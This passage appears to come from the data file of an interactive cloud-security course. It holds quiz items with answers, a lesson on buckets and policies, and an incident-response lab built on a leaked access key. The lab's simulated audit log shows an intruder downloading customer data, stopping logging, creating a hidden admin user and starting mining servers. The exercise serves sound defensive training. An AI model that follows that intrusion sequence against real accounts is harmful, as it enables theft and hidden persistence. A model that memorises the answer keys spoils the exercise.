all.",promptHtml:"No policy says anything about an action. Is it allowed?",optionsHtml:["Yes, but only for reading, not for changes","No, it needs something that allows it","Only for users with a second factor","Yes, until something forbids it"],explHtml:"This is called implicit deny. A new user can do nothing at all."},{id:"q3",prompt:"A partner needs one file, once. What is the best way?",options:["A signed link that ends after a short time","Make the object public and hope","Send them your access key","Make the bucket public for an hour"],correct:0,explanation:"The link works for one object, for the time that you choose. Whoever has the link can use it, so send it carefully.",promptHtml:"A partner needs one file, once. What is the best way?",optionsHtml:["A signed link that ends after a short time","Make the object public and hope","Send them your access key","Make the bucket public for an hour"],explHtml:"The link works for one object, for the time that you choose. Whoever has the link can use it, so send it carefully."},{id:"q4",prompt:"Why is a role on a server better than an access key in a file?",options:["It has more rights than a user can get","Its keys are temporary, and are not stored","It also works without the internet","It is cheaper, because keys cost money"],correct:1,explanation:"A key in a file ends up in backups, images and Git. The keys of a role are valid for some hours only.",promptHtml:"Why is a role on a server better than an access key in a file?",optionsHtml:["It has more rights than a user can get","Its keys are temporary, and are not stored","It also works without the internet","It is cheaper, because keys cost money"],explHtml:"A key in a file ends up in backups, images and Git. The keys of a role are valid for some hours only."},{id:"q5",prompt:'In a bucket policy, `"Principal": "*"` with `"Effect": "Allow"` means:',options:["Everybody, with or without an account","All users of your account","All administrators of the provider","Nobody, because the name is missing"],correct:0,explanation:"The star means everybody. For a public website that is right. For anything else, it is the beginning of a news story.",promptHtml:"In a bucket policy, <code>&quot;Principal&quot;: &quot;*&quot;</code> with <code>&quot;Effect&quot;: &quot;Allow&quot;</code> means:",optionsHtml:["Everybody, with or without an account","All users of your account","All administrators of the provider","Nobody, because the name is missing"],explHtml:"The star means everybody. For a public website that is right. For anything else, it is the beginning of a news story."}],groups:[{title:"Files in a bucket",checks:["make","up","anon","sign","ver","rescue"]},{title:"Open to the world, but only a little",checks:["www"]},{title:"People and their rights",checks:["user","policy","sim","martin","role"]}],walk:`<ol>
<li><code>skerry storage mb sky://harbourline-manifests</code></li>
<li><code>skerry storage cp ~/manifests sky://harbourline-manifests/ --recursive</code></li>
<li><code>curl https://harbourline-manifests.storage.skerry.example/aurora.csv</code>: AccessDenied</li>
<li><code>skerry storage presign sky://harbourline-manifests/aurora.csv --expires-in 600</code>, and <code>curl</code> with the link in quotes</li>
<li><code>skerry storage put-bucket-versioning --bucket harbourline-manifests --versioning-configuration Status=Enabled</code></li>
<li><code>list-object-versions</code>, then <code>delete-object</code> with the id of the marker</li>
<li>Two settings off, then a policy for <code>harbourline-www/public/*</code></li>
<li><code>create-user</code>, <code>create-group</code>, <code>add-user-to-group</code></li>
<li><code>create-policy</code>, <code>attach-group-policy</code></li>
<li><code>simulate-principal-policy</code>: implicitDeny</li>
<li><code>get-bucket-policy</code>: OnlyPeopleOffice</li>
<li><code>create-policy</code>, <code>create-role</code>, <code>attach-role-policy</code>, <code>associate-instance-role</code></li>
</ol>
`,lessonHtml:`<h2 id="s-what-you-ll-learn">What you&#39;ll learn</h2>
<ul>
<li>How files are stored in a cloud</li>
<li>How to share one file, and how to publish a website</li>
<li>How versions save you from mistakes</li>
<li>How users, groups, roles and policies work together</li>
<li>How to write a policy that allows only what is needed</li>
</ul>
<h2 id="s-buckets-and-objects">Buckets and objects</h2>
<p><strong>Object storage</strong> keeps files in <strong>buckets</strong>. A file is called an <strong>object</strong>, and its full name is the <strong>key</strong>, for example <code>contracts/2026-north.txt</code>. There are no real folders. The slash is only a letter in the name, but consoles show it like a folder.</p>
<p>You do not open an object and change one line, as on a disk. You write it as a whole, or read it as a whole. In return, it never gets full, it is cheap, and copies are kept in several buildings.</p>
<p>The name of a bucket is <strong>unique in the whole world</strong>, for all customers. So <code>test</code> is taken. The name is part of the web address:</p>
<pre><code>https://harbourline-docs.storage.skerry.example/contracts/2026-north.txt
</code></pre>
<div class="md-t"><table>
<thead>
<tr>
<th>Command</th>
<th>Meaning</th>
</tr>
</thead>
<tbody><tr>
<td><code>skerry storage mb sky://NAME</code></td>
<td>Make a bucket</td>
</tr>
<tr>
<td><code>skerry storage ls sky://NAME</code></td>
<td>What is in it</td>
</tr>
<tr>
<td><code>skerry storage cp FILE sky://NAME/</code></td>
<td>Copy, in both directions. <code>--recursive</code> for a folder</td>
</tr>
<tr>
<td><code>skerry storage sync FOLDER sky://NAME</code></td>
<td>Copy only what is new or different</td>
</tr>
<tr>
<td><code>skerry storage rm sky://NAME/KEY</code></td>
<td>Delete</td>
</tr>
</tbody></table></div>
<h2 id="s-who-can-read-it">Who can read it</h2>
<p>A new bucket is <strong>private</strong>. Without an account and a right, everybody gets <code>403 AccessDenied</code>. There are three ways to let somebody in:</p>
<div class="md-t"><table>
<thead>
<tr>
<th>Way</th>
<th>For</th>
</tr>
</thead>
<tbody><tr>
<td>A policy for a user, a group or a role</td>
<td>People and servers of your own account</td>
</tr>
<tr>
<td>A <strong>signed link</strong></td>
<td>One person, one object, for a short time</td>
</tr>
<tr>
<td>A <strong>bucket policy</strong> for everybody</td>
<td>Things that are really public</td>
</tr>
</tbody></table></div>
<p>A signed link contains a signature made with your key. Whoever has it can read the object until it ends:</p>
<pre><code>skerry storage presign sky://harbourline-manifests/aurora.csv --expires-in 600
</code></pre>
<h2 id="s-block-public-access">Block public access</h2>
<p>So many companies have opened buckets by mistake that the providers added a second lock. It has four settings, and is <strong>on</strong> for every new bucket:</p>
<div class="md-t"><table>
<thead>
<tr>
<th>Setting</th>
<th>Effect</th>
</tr>
</thead>
<tbody><tr>
<td><code>BlockPublicAcls</code></td>
<td>Refuses to make single objects public</td>
</tr>
<tr>
<td><code>IgnorePublicAcls</code></td>
<td>Ignores single public objects that are there already</td>
</tr>
<tr>
<td><code>BlockPublicPolicy</code></td>
<td>Refuses a policy that opens the bucket</td>
</tr>
<tr>
<td><code>RestrictPublicBuckets</code></td>
<td>Ignores such a policy that is there already</td>
</tr>
</tbody></table></div>
<p>An <strong>ACL</strong> (access control list) is the older way to open a single object. Do not use it for new things.</p>
<p>For a website, you have to switch off the two settings for policies, and then write the policy. Two locks, so nobody does it by accident:</p>
<pre><code>skerry storage put-public-access-block --bucket harbourline-www \\
  --public-access-block-configuration BlockPublicAcls=true,IgnorePublicAcls=true,BlockPublicPolicy=false,RestrictPublicBuckets=false
</code></pre>
<h2 id="s-versions">Versions</h2>
<p>With <strong>versioning</strong>, a bucket keeps the old version when an object is written again. Deleting only puts a <strong>delete marker</strong> on top. Remove the marker, and the object is back:</p>
<pre><code>skerry storage list-object-versions --bucket harbourline-docs
skerry storage delete-object --bucket harbourline-docs --key contracts/2026-north.txt --version-id marker-...
</code></pre>
<p>This helps against tired people and against ransomware, as long as the attacker may not delete versions, too.</p>
<h2 id="s-users-groups-and-roles">Users, groups and roles</h2>
<div class="md-t"><table>
<thead>
<tr>
<th>Thing</th>
<th>What it is</th>
</tr>
</thead>
<tbody><tr>
<td><strong>User</strong></td>
<td>A person or a program, with a password or access keys</td>
</tr>
<tr>
<td><strong>Group</strong></td>
<td>Users with the same job. Give rights to groups, not to single people</td>
</tr>
<tr>
<td><strong>Role</strong></td>
<td>Rights without a password. A server, a service or a person takes it for some hours</td>
</tr>
<tr>
<td><strong>Policy</strong></td>
<td>A document that says what is allowed</td>
</tr>
<tr>
<td><strong>root</strong></td>
<td>The owner of the account. Can do everything. Use it only for emergencies, with a second factor</td>
</tr>
</tbody></table></div>
<p>A new user can do <strong>nothing</strong>. Every right is given by a policy.</p>
<p>For a program on a cloud server, use a <strong>role</strong>, never an access key in a file. The server gets temporary keys by itself, through the metadata service of the last lab.</p>
<h2 id="s-policies">Policies</h2>
<p>A policy is JSON. Each <strong>statement</strong> answers: allow or deny, which action, on which resource?</p>
<pre><code>{
  &quot;Version&quot;: &quot;2024-05-01&quot;,
  &quot;Statement&quot;: [
    {
      &quot;Sid&quot;: &quot;ListDocs&quot;,
      &quot;Effect&quot;: &quot;Allow&quot;,
      &quot;Action&quot;: &quot;storage:ListBucket&quot;,
      &quot;Resource&quot;: &quot;srn:skerry:storage:::harbourline-docs&quot;
    },
    {
      &quot;Sid&quot;: &quot;ReadDocs&quot;,
      &quot;Effect&quot;: &quot;Allow&quot;,
      &quot;Action&quot;: &quot;storage:GetObject&quot;,
      &quot;Resource&quot;: &quot;srn:skerry:storage:::harbourline-docs/*&quot;
    }
  ]
}
</code></pre>
<div class="md-t"><table>
<thead>
<tr>
<th>Part</th>
<th>Meaning</th>
</tr>
</thead>
<tbody><tr>
<td><code>Version</code></td>
<td>Version of the policy language. Always the same text</td>
</tr>
<tr>
<td><code>Sid</code></td>
<td>A name for the statement, if you like</td>
</tr>
<tr>
<td><code>Effect</code></td>
<td><code>Allow</code> or <code>Deny</code></td>
</tr>
<tr>
<td><code>Action</code></td>
<td><code>service:Operation</code>. A star stands for anything: <code>storage:Get*</code></td>
</tr>
<tr>
<td><code>Resource</code></td>
<td>The full name, here an <strong>SRN</strong>. A bucket and the objects in it are two different resources: with and without <code>/*</code></td>
</tr>
<tr>
<td><code>Principal</code></td>
<td>Who? Only in policies that hang on a bucket. <code>&quot;*&quot;</code> is everybody</td>
</tr>
<tr>
<td><code>Condition</code></td>
<td>Only if ..., for example from a certain address</td>
</tr>
</tbody></table></div>
<p><strong>How the cloud decides:</strong></p>
<ol>
<li>Is there a matching <code>Deny</code> anywhere? Then <strong>no</strong>. This is an <em>explicit deny</em></li>
<li>Is there a matching <code>Allow</code>? Then <strong>yes</strong></li>
<li>Otherwise <strong>no</strong>. This is an <em>implicit deny</em></li>
</ol>
<p>So a bucket policy with <code>Deny</code> stops even an administrator. He could change the policy, but that would be in the audit log.</p>
<p>You can test a policy without doing anything:</p>
<pre><code>skerry identity simulate-principal-policy --user-name lily \\
  --action-names storage:DeleteObject --resource-srns &#39;srn:skerry:storage:::harbourline-docs/*&#39;
</code></pre>
<p><strong>Least privilege</strong> in practice: start with nothing, add what is missing, avoid stars, and look again after some months.</p>
<h2 id="s-further-reading">Further reading</h2>
<ul>
<li><a href="https://www.json.org/json-en.html" target="_blank" rel="noopener noreferrer">Introducing JSON</a></li>
<li><a href="https://cheatsheetseries.owasp.org/cheatsheets/Authorization_Cheat_Sheet.html" target="_blank" rel="noopener noreferrer">OWASP Authorization Cheat Sheet</a></li>
<li><a href="https://csrc.nist.gov/glossary/term/least_privilege" target="_blank" rel="noopener noreferrer">Least privilege, NIST glossary</a></li>
</ul>
`,module:"07-virtualisation",rabbits:[{id:"eleven",title:"Eleven nines",story:"Big object stores promise 99.999999999 percent durability a year. With ten million files, you would lose one every ten thousand years. That is longer than people have written things down. It does not help at all against somebody who has the right to delete them.",clue:"How many letters has the word for never losing a file? Ask `echo 99.999999999`.",when:"tried(/99\\.9{3,}/)",link:["Eleven nines, explained by Backblaze","https://www.backblaze.com/blog/cloud-storage-durability/"],clueHtml:"How many letters has the word for never losing a file? Ask <code>echo 99.999999999</code>."},{id:"elastic",title:"The bucket and the pigeon",story:"In 2009, a South African company had enough of its slow internet line. It tied a memory card with 4 GB to a pigeon called Winston, and let him fly 80 kilometres. He won: when the card was copied, the line had moved 4 percent. Cloud providers later built the same idea as a truck.",clue:"Try to upload something with `--pigeon`, or say hello to `winston`.",when:"tried(/pigeon|winston/i)",link:["Pigeon versus broadband, The Register","https://www.theregister.com/offbeat/2009/09/10/sa-pigeon-outpaces-broadband/983126"],clueHtml:"Try to upload something with <code>--pigeon</code>, or say hello to <code>winston</code>."},{id:"centcom",title:"Not a very secret name",story:"In 2017, a researcher typed names into a browser and found three buckets of the American military, open to anybody with a free account. Inside were about 1.8 billion posts, collected from social networks. The names of the buckets? centcom-backup, centcom-archive and pacom-archive.",clue:"Guess like a researcher: try to list a bucket whose name ends in `-backup`.",when:"tried(/(sky|https):\\/\\/[\\w-]+-(backup|archive)/)",link:["Pentagon buckets, UpGuard","https://www.upguard.com/labs/data-leaks/cloud-leak-centcom"],clueHtml:"Guess like a researcher: try to list a bucket whose name ends in <code>-backup</code>."}]},{schema_version:1,id:"15-cloud-mistakes",title:"The account is not alone",summary:"The bill has grown overnight. Find out who is in your cloud, throw them out, and repair the mistakes that let them in.",track:"core",difficulty:"advanced",estimated_minutes:65,tags:["cloud","misconfiguration","audit-log","leaked-keys","incident","budgets"],objectives:["Read the signs of a stolen access key","Follow a stranger through the audit log","Throw them out in the right order","Find and repair the usual mistakes in a cloud account","Set up alarms for the next time"],standards:{nist:["SP 800-61","SP 800-210"],mitre_attack:["T1078.004","T1098.001","T1136.003","T1496","T1530","T1562.008"],cwe:["CWE-798","CWE-732"],cis:["Control 5","Control 6","Control 8"]},lesson:"lesson.md",desktop:{machine:"linux",kits:["cloud"],apps:["console","terminal","editor","guide"],open:["console"],banner:!1,notify:{title:"Is this normal?",body:"From Mary: the cloud cost less than two euros a day until Monday. This morning it was over a hundred. Martin says that he did nothing. But he remembers that he has put a script on a public code page yesterday. You are administrator now. Please hurry.",icon:"report"},files:[{path:"/home/learner/from-martin.txt",content:`This is the script that I shared. It copies the backup.

  #!/bin/bash
  export SKERRY_ACCESS_KEY_ID=SKAKD3PL0Y7N2QX84JTM
  export SKERRY_SECRET_ACCESS_KEY=xxxxx   (the real one was in it, sorry)
  skerry storage cp /srv/backup.tar.gz sky://harbourline-backup/

I have deleted the page this morning. So it is fine now, right?
`}],cloud:{account:{name:"Harbourline",rootMfa:!1},trail:{on:!1,bucket:"harbourline-logs"},users:[{name:"learner",policies:["AdministratorAccess"],mfa:!0,console:!0,last:0,keys:[{age:12,used:1}]},{name:"ops",policies:["AdministratorAccess"],mfa:!0,console:!0,last:2},{name:"martin",policies:["ComputeFullAccess"],mfa:!1,console:!0,last:1},{name:"deploy",policies:["deploy-all"],keys:[{id:"SKAKD3PL0Y7N2QX84JTM",secret:"q8ZtR4vNw2LsYb7KcHx3PmDj9FaEu6GiVoXk5TrQ",age:80,used:0}]},{name:"old-scanner",policies:["StorageReadOnlyAccess"],keys:[{id:"SKAK0LDSC4NN3RB7WQ2E",age:420,used:310}]},{name:"svc-monitor",policies:["AdministratorAccess"],age:.4,keys:[{id:"SKAKZ9M0N1T0RP4X6KHD",age:.4,used:.3}]}],policies:[{name:"deploy-all",desc:"For the backup script. TODO: make it smaller",age:80,doc:{Version:"2024-05-01",Statement:[{Effect:"Allow",Action:"*",Resource:"*"}]}}],sgs:[{name:"web-sg",desc:"Shop front",in:["22 0.0.0.0/0","80 0.0.0.0/0","443 0.0.0.0/0"]},{name:"db-sg",desc:"Shop database",in:["5432 0.0.0.0/0"]},{name:"open",region:"south-1",desc:"x",in:["22 198.51.100.201/32"]}],instances:[{name:"shop-web",type:"s1.small",sgs:["web-sg"],web:`<h1>Harbourline shop</h1>
`,age:200,encrypted:!0},{name:"shop-db",type:"s1.medium",sgs:["db-sg"],ports:[5432],age:200,encrypted:!0,disk:40},{name:"node-1",type:"g1.xlarge",region:"south-1",sgs:["open"],age:.42,by:"deploy",encrypted:!0,cpu:99},{name:"node-2",type:"g1.xlarge",region:"south-1",sgs:["open"],age:.42,by:"deploy",encrypted:!0,cpu:99},{name:"node-3",type:"g1.xlarge",region:"south-1",sgs:["open"],age:.42,by:"deploy",encrypted:!0,cpu:99}],buckets:[{name:"harbourline-backup",block:!1,policy:{Version:"2024-05-01",Statement:[{Sid:"Test",Effect:"Allow",Principal:"*",Action:"storage:GetObject",Resource:"srn:skerry:storage:::harbourline-backup/*"}]},objects:[{key:"backup-2026-11-16.tar.gz",size:812004311,age:2},{key:"backup-2026-11-09.tar.gz",size:809331020,age:9},{key:"customers-2026.csv",body:`id,name,city
(312 lines, fictional)
`,size:20411,age:40},{key:"readme.txt",body:`Backups of the shop. Every Monday.
`,age:200}]},{name:"harbourline-logs",objects:[{key:"audit/2026-11-16.json.gz",size:48211,age:2},{key:"audit/2026-11-17.json.gz",size:9120,age:1}]}],costs:{days:48,base:{compute:1.44,storage:.12,network:.24},spikes:[{service:"compute",region:"south-1",from:1,to:1,eur:9.9},{service:"compute",region:"south-1",from:0,to:0,eur:254}]},events:[{t:"2026-11-16 03:00:04",user:"deploy",key:"SKAKD3PL0Y7N2QX84JTM",service:"storage",op:"PutObject",res:"srn:skerry:storage:::harbourline-backup/backup-2026-11-16.tar.gz"},{t:"2026-11-16 08:15:33",user:"ops",service:"compute",op:"RebootInstances",params:{instanceIds:["shop-web"]},agent:"console.skerry.example"},{t:"2026-11-17 13:20:51",user:"martin",service:"compute",op:"CreateTags",agent:"console.skerry.example"},{t:"2026-11-17 22:41:10",user:"deploy",key:"SKAKD3PL0Y7N2QX84JTM",service:"identity",op:"GetCallerIdentity",ip:"198.51.100.201",agent:"python-requests/2.31"},{t:"2026-11-17 22:41:25",user:"deploy",key:"SKAKD3PL0Y7N2QX84JTM",service:"identity",op:"ListUsers",ip:"198.51.100.201",agent:"python-requests/2.31"},{t:"2026-11-17 22:41:39",user:"deploy",key:"SKAKD3PL0Y7N2QX84JTM",service:"storage",op:"ListBuckets",ip:"198.51.100.201",agent:"python-requests/2.31"},{t:"2026-11-17 22:43:02",user:"deploy",key:"SKAKD3PL0Y7N2QX84JTM",service:"storage",op:"GetObject",ip:"198.51.100.201",agent:"skerry-cli/2.8",res:"srn:skerry:storage:::harbourline-backup/customers-2026.csv"},{t:"2026-11-17 22:50:11",user:"deploy",key:"SKAKD3PL0Y7N2QX84JTM",service:"audit",op:"StopLogging",ip:"198.51.100.201",params:{name:"harbourline-trail"}},{t:"2026-11-17 22:52:47",user:"deploy",key:"SKAKD3PL0Y7N2QX84JTM",service:"identity",op:"CreateUser",ip:"198.51.100.201",params:{userName:"svc-monitor"}},{t:"2026-11-17 22:52:58",user:"deploy",key:"SKAKD3PL0Y7N2QX84JTM",service:"identity",op:"AttachUserPolicy",ip:"198.51.100.201",params:{userName:"svc-monitor",policyName:"AdministratorAccess"}},{t:"2026-11-17 22:53:09",user:"deploy",key:"SKAKD3PL0Y7N2QX84JTM",service:"identity",op:"CreateAccessKey",ip:"198.51.100.201",params:{userName:"svc-monitor"}},{t:"2026-11-17 23:04:30",user:"deploy",key:"SKAKD3PL0Y7N2QX84JTM",service:"compute",op:"RunInstances",ip:"198.51.100.201",region:"south-1",params:{instanceType:"g1.xlarge",count:10},err:"InstanceLimitExceeded",msg:"You have requested more servers than your current limit allows"},{t:"2026-11-17 23:05:40",user:"deploy",key:"SKAKD3PL0Y7N2QX84JTM",service:"compute",op:"RunInstances",ip:"198.51.100.201",region:"south-1",params:{instanceType:"g1.xlarge",count:3}},{t:"2026-11-18 01:58:12",user:"svc-monitor",key:"SKAKZ9M0N1T0RP4X6KHD",service:"compute",op:"DescribeInstances",ip:"198.51.100.201",region:"south-1",agent:"skerry-cli/2.8"}]}},checks:[{id:"count",title:"Start with the Advisor of the console. It knows the usual mistakes. How many findings are CRITICAL?",type:"answer_submitted",prompt:"Number",accept:["3","three"],see:{t:"The usual mistakes",id:"s-the-usual-mistakes"},near:[{k:"ans",v:"4",html:"Count only the ones with CRITICAL. HIGH is the next level."}],hints:["Console Home counts the findings. The service Advisor shows them all.","In the terminal: <code>skerry advisor list-findings --severity CRITICAL</code>","There are <strong>3</strong>: root without a second factor, a public bucket, and an open database."],learnHtml:"The Advisor compares your settings with a list of known mistakes. It is a good first look. It cannot tell you that somebody is in the account, but it shows you which doors were open.",answer:{v:"3"},titleHtml:"Start with the Advisor of the console. It knows the usual mistakes. How many findings are CRITICAL?"},{id:"region",title:"Now the money. Harbourline works in `north-1` only. In which region have the new costs appeared?",type:"answer_submitted",prompt:"Region",accept:["south-1","south-1, porto","porto"],see:{t:"A key has been stolen",id:"s-a-key-has-been-stolen"},near:[{k:"ans",v:"north-1",html:"That is where the shop runs. Look for the region that should be empty."},{k:"ans",v:"west-1",html:"Nothing runs there. Look at the third region."}],hints:["Billing, Bills, and choose By region.","Console Home also shows how many servers run in each region.","The costs come from <strong>south-1</strong>, in Porto."],learnHtml:"The bill is often the first sign, because nobody looks at the regions that are not used. Thieves know that.",answer:{v:"south-1"},titleHtml:"Now the money. Harbourline works in <code>north-1</code> only. In which region have the new costs appeared?"},{id:"who",title:"Three large servers run there. The audit log knows the user who started them. Which one?",type:"answer_submitted",prompt:"User",accept:["deploy"],see:{t:"A key has been stolen",id:"s-a-key-has-been-stolen"},near:[{k:"ans",v:"svc-monitor",html:"This user has only looked at the servers later. Who started them?"},{k:"ans",v:"martin",html:"It was his script. But the log names another user."}],hints:["The event is called RunInstances. Search for it in the Audit log.","<code>skerry audit lookup-events --lookup-attributes AttributeKey=EventName,AttributeValue=RunInstances</code>","It was <strong>deploy</strong>, from 198.51.100.201. The office has another address."],learnHtml:"Every start of a server is an event. The audit log was even switched off for a time, but the event history of the console still has the last 90 days.",answer:{v:"deploy"},titleHtml:"Three large servers run there. The audit log knows the user who started them. Which one?"},{id:"key",title:"`deploy` is not a person. It is the key from the script of Martin. Make this key useless, now",type:"simulated_state",condition:"keyoff(SKAKD3PL0Y7N2QX84JTM)",see:{t:"The right order",id:"s-the-right-order"},near:[{k:"if",cond:"cannot(deploy, compute:RunInstances) && !keyoff(SKAKD3PL0Y7N2QX84JTM)",html:"You have taken rights away from deploy. Good, but the key still works. Switch it off as well."}],hints:["Console: Identity, Users, deploy, Security credentials, Deactivate.","Terminal: <code>update-access-key</code> with <code>--status Inactive</code>. The id is in <code>~/from-martin.txt</code>.","<code>skerry identity update-access-key --user-name deploy --access-key-id SKAKD3PL0Y7N2QX84JTM --status Inactive</code>"],learnHtml:"First contain, then think. Martin has deleted the page, but the thief has a copy. While the key works, everything that you repair can be broken again. <code>Inactive</code> stops it at once, and you can still see its history.",answer:{cmds:["skerry identity update-access-key --user-name deploy --access-key-id SKAKD3PL0Y7N2QX84JTM --status Inactive"]},titleHtml:"<code>deploy</code> is not a person. It is the key from the script of Martin. Make this key useless, now"},{id:"door",title:"Thieves like to have a second key. What is the name of the user that they have made?",type:"answer_submitted",prompt:"User",accept:["svc-monitor"],see:{t:"The right order",id:"s-the-right-order"},near:[{k:"ans",v:"old-scanner",html:"That one is old, and was there before. Look into the night of 17 November."},{k:"ans",v:"deploy",html:"That was the first door. What did deploy make?"}],hints:["Which events of <code>deploy</code> in the night have changed something in Identity?","Search the audit log for CreateUser, and open the event.","The new user is called <strong>svc-monitor</strong>. It got AdministratorAccess ten seconds later."],learnHtml:"You have closed one door. Now think like a thief: a key can be switched off at any time, so you would make a second one, with a harmless name.",answer:{v:"svc-monitor"},titleHtml:"Thieves like to have a second key. What is the name of the user that they have made?"},{id:"out",title:"Close this second door, too. No key and no rights may be left for `svc-monitor`",type:"simulated_state",condition:"nocuser(svc-monitor) || nokeys(svc-monitor) && cannot(svc-monitor, identity:CreateUser)",see:{t:"The right order",id:"s-the-right-order"},near:[{k:"if",cond:"keyoff(SKAKZ9M0N1T0RP4X6KHD) && !cannot(svc-monitor, identity:CreateUser)",html:"The key is off. The user still has AdministratorAccess. Detach it, and delete the user."},{k:"if",cond:"cannot(svc-monitor, identity:CreateUser) && !nokeys(svc-monitor)",html:"The rights are gone, but the key still works. Delete it."}],hints:["Three steps: delete the key, detach the policy, delete the user.","Console: Identity, Users, svc-monitor. Terminal: <code>delete-access-key</code>, <code>detach-user-policy</code>, <code>delete-user</code>.","The three commands are in the answer below."],learnHtml:"This user has a key of its own, and all rights. It must go completely. The cloud deletes a user only when keys, policies and groups are gone.",answer:{cmds:["skerry identity delete-access-key --user-name svc-monitor --access-key-id SKAKZ9M0N1T0RP4X6KHD","skerry identity detach-user-policy --user-name svc-monitor --policy-name AdministratorAccess","skerry identity delete-user --user-name svc-monitor"]},titleHtml:"Close this second door, too. No key and no rights may be left for <code>svc-monitor</code>"},{id:"miners",title:"Now stop the costs: terminate all servers in the wrong region",type:"simulated_state",condition:"region(south-1, 0) && server(shop-web) && server(shop-db)",see:{t:"The right order",id:"s-the-right-order"},near:[{k:"cmd",re:"stop-instances",fl:"",html:"Stopped servers can be started again, and their disks cost money. These are not yours: terminate them."},{k:"cmd",re:"terminate-instances (?!.*south-1)",fl:"",html:"The command looks into north-1, where the shop is. Add <code>--region south-1</code>."},{k:"if",cond:"noserver(shop-web) || noserver(shop-db)",html:"Oh no, that was the shop! Use Reset at the top right, and start again. This is why protection against termination exists."}],hints:["Console: change the region to south-1, Compute, Instances, tick all three, Terminate.","Terminal: <code>terminate-instances</code> with <code>--region south-1</code>, and the three names.","<code>skerry compute terminate-instances --region south-1 --instance-ids node-1 node-2 node-3</code>"],learnHtml:"Three servers with graphics cards, at more than three euros an hour each. In a real case, you would first make a snapshot of one disk, for the investigation. Look twice at the region, before you terminate anything.",answer:{cmds:["skerry compute terminate-instances --region south-1 --instance-ids node-1 node-2 node-3"]},titleHtml:"Now stop the costs: terminate all servers in the wrong region"},{id:"trail",title:"At 22:50, they switched something off, so that nobody sees them. Switch it on again",type:"simulated_state",condition:"trailon()",see:{t:"The right order",id:"s-the-right-order"},near:[{k:"cmd",re:"describe-trails",fl:"",html:"<code>IsLogging</code> is false. Start it with <code>start-logging</code>."}],hints:["Console: Audit log, Trail.","Terminal: <code>skerry audit describe-trails</code> shows the name. The operation is <code>start-logging</code>.","<code>skerry audit start-logging --name harbourline-trail</code>"],learnHtml:"Without the trail, the log is not written into the bucket any more. An intruder who wants to stay switches it off. A good alarm would have told you at 22:50.",answer:{cmds:["skerry audit start-logging --name harbourline-trail"]},titleHtml:"At 22:50, they switched something off, so that nobody sees them. Switch it on again"},{id:"data",title:"Mary has to know whether data is gone. Which file did they download from `harbourline-backup`?",type:"answer_submitted",prompt:"File",accept:["customers-2026.csv","harbourline-backup/customers-2026.csv"],see:{t:"The right order",id:"s-the-right-order"},near:[{k:"ans",v:"backup-2026-11-16.tar.gz",html:"This one was written by the backup script itself, PutObject. Look for GetObject."}],hints:["Downloads are the event GetObject. In the console, you have to tick Read-only events, too.","<code>skerry audit lookup-events --lookup-attributes AttributeKey=EventName,AttributeValue=GetObject</code>","They took <strong>customers-2026.csv</strong>."],learnHtml:"Now you can breathe, and look at the damage. For Mary, this is the most important answer: were there data about people in it? If yes, there are laws about whom you have to tell, and how fast.",answer:{v:"customers-2026.csv"},titleHtml:"Mary has to know whether data is gone. Which file did they download from <code>harbourline-backup</code>?"},{id:"bucket",title:"They did not even need the key for that: the whole world can read this bucket. Close it, with all four settings",type:"simulated_state",condition:"bucketprivate(harbourline-backup) && bucketblock(harbourline-backup)",see:{t:"The usual mistakes",id:"s-the-usual-mistakes"},near:[{k:"if",cond:"bucketprivate(harbourline-backup) && !bucketblock(harbourline-backup)",html:"It is closed now, but the next wrong policy opens it again. Turn on all four settings."}],hints:["Console: Storage, harbourline-backup, Permissions, Block public access, Edit.","Terminal: <code>put-public-access-block</code>, with all four settings on true.","The command is in the answer below. You can also delete the policy."],learnHtml:"Somebody has written a policy for a test, and forgotten it. The statement is even called Test. With all four settings of Block public access, such a policy has no effect, whatever it says.",answer:{cmds:["skerry storage put-public-access-block --bucket harbourline-backup --public-access-block-configuration BlockPublicAcls=true,IgnorePublicAcls=true,BlockPublicPolicy=true,RestrictPublicBuckets=true","skerry storage delete-bucket-policy --bucket harbourline-backup"]},titleHtml:"They did not even need the key for that: the whole world can read this bucket. Close it, with all four settings"},{id:"ports",title:"The database `shop-db` is open to the whole internet, and so is SSH of `shop-web`. Allow the database only for servers of `web-sg`, and SSH only for the office, 203.0.113.20",type:"simulated_state",condition:"ruled(db-sg, 5432, web-sg) && sgclosed(db-sg, 5432) && worldclosed(shop-web, 22) && ruled(web-sg, 22, 203.0.113.20/32) && worldopen(shop-web, 80)",see:{t:"The usual mistakes",id:"s-the-usual-mistakes"},near:[{k:"if",cond:"sgclosed(db-sg, 5432) && !ruled(db-sg, 5432, web-sg)",html:"The database is closed for the world, and for the shop, too. Allow the group <code>web-sg</code>."},{k:"if",cond:"ruled(db-sg, 5432, web-sg) && !sgclosed(db-sg, 5432)",html:"The new rule is right. The old one with 0.0.0.0/0 is still there."},{k:"if",cond:"worldclosed(shop-web, 80)",html:"Careful, the customers cannot reach the shop any more. Port 80 and 443 stay open for everybody."},{k:"if",cond:"ruled(db-sg, 5432, web-sg) && sgclosed(db-sg, 5432) && !worldclosed(shop-web, 22)",html:"The database is right. Now SSH in the group <code>web-sg</code>."}],hints:["<code>db-sg</code>: 5432 from the group <code>web-sg</code>. <code>web-sg</code>: 22 from 203.0.113.20/32. Then remove the two rules with 0.0.0.0/0 for 5432 and 22.","In the terminal, a group is the source with <code>--source-group web-sg</code>.","The four commands are in the answer below."],learnHtml:"A database needs exactly one kind of visitor: the web servers. A security group can be the source of a rule, so you do not even need addresses. Always add the right rule first, and then remove the wrong one.",answer:{cmds:["skerry network authorize-security-group-ingress --group-name db-sg --protocol tcp --port 5432 --source-group web-sg","skerry network revoke-security-group-ingress --group-name db-sg --protocol tcp --port 5432 --cidr 0.0.0.0/0","skerry network authorize-security-group-ingress --group-name web-sg --protocol tcp --port 22 --cidr 203.0.113.20/32","skerry network revoke-security-group-ingress --group-name web-sg --protocol tcp --port 22 --cidr 0.0.0.0/0"]},titleHtml:"The database <code>shop-db</code> is open to the whole internet, and so is SSH of <code>shop-web</code>. Allow the database only for servers of <code>web-sg</code>, and SSH only for the office, 203.0.113.20"},{id:"small",title:"The policy `deploy-all` allows everything. Change its document: only `storage:PutObject`, and only into `harbourline-backup`",type:"simulated_state",condition:"can(deploy, storage:PutObject, srn:skerry:storage:::harbourline-backup/x.tar.gz) && cannot(deploy, storage:GetObject, srn:skerry:storage:::harbourline-backup/customers-2026.csv) && cannot(deploy, compute:RunInstances) && cannot(deploy, identity:CreateUser)",see:{t:"Keys and rights",id:"s-keys-and-rights"},near:[{k:"if",cond:"can(deploy, storage:GetObject, srn:skerry:storage:::harbourline-backup/customers-2026.csv)",html:"deploy can still read the backups. The script only has to write: 